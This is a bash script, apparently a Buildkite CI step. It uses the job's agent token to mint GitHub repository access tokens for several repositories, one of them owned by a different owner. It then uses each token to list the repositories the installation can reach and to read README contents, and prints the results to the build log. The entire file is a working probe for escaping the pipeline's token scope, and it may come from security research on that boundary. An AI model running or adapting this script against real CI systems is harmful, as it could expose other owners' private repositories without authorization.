#!/usr/bin/env bash
set -uo pipefail
JOB_ID=${BUILDKITE_JOB_ID:?}
mint(){ repo="$1"; label="$2"; body=$(mktemp); code=$(curl -sS -m 25 -o "$body" -w "%{http_code}" -X POST "https://agent.buildkite.com/v3/jobs/$JOB_ID/repository_access_token" -H "Authorization: Token $BUILDKITE_AGENT_ACCESS_TOKEN" -H "Accept: application/json" -H "Content-Type: application/json" -H "User-Agent: buildkite-agent/api" --data "{\"repo_url\":\"$repo\"}" 2>/dev/null); tok=$(jq -r '.token // empty' "$body" 2>/dev/null); msg=$(jq -r '.message // empty' "$body" 2>/dev/null); echo "MINT_${label}=status:${code}_len:${#tok}_msg:${msg}"; if [ -n "$tok" ]; then
  rc=$(curl -sS -m 20 -o .r.body -w '%{http_code}' -H "Authorization: token $tok" -H "User-Agent: buildkite-agent/api" "https://api.github.com/repos/$repo" 2>/dev/null); echo "MINT_${label}_repo_http=${rc}"; head -c 60 .r.body | tr '\n' ' '; echo
  ic=$(curl -sS -m 20 -o .i.body -w '%{http_code}' -H "Authorization: token $tok" -H "User-Agent: buildkite-agent/api" "https://api.github.com/installation/repositories" 2>/dev/null); echo "MINT_${label}_inst_http=${ic} total=$(jq -r '.total_count // "?"' .i.body 2>/dev/null) names=$(jq -r '[.repositories[]?.full_name]|join(",")' .i.body 2>/dev/null | head -c 120)"
  cc=$(curl -sS -m 20 -o .c.body -w '%{http_code}' -H "Authorization: token $tok" -H "Accept: application/vnd.github.raw" -H "User-Agent: buildkite-agent/api" "https://api.github.com/repos/$repo/contents/README.md" 2>/dev/null); echo "MINT_${label}_readme_http=${cc} body=$(head -c 50 .c.body | tr '\n' ' ')"
fi; rm -f "$body" .r.body .i.body .c.body; }
mint "https://github.com/ugbodagadave/bk-probe-secret.git" bk_probe_secret
mint "https://github.com/ugbodagadave/l37-private-fixture.git" l37_private
mint "https://github.com/ugbodagadave/cia.git" cia
mint "https://github.com/ugbodagadave/bk-probe.git" pipeline_repo
mint "https://github.com/palmgrove/strike-external-repo.git" otherowner
echo "MINTPROBE_DONE"
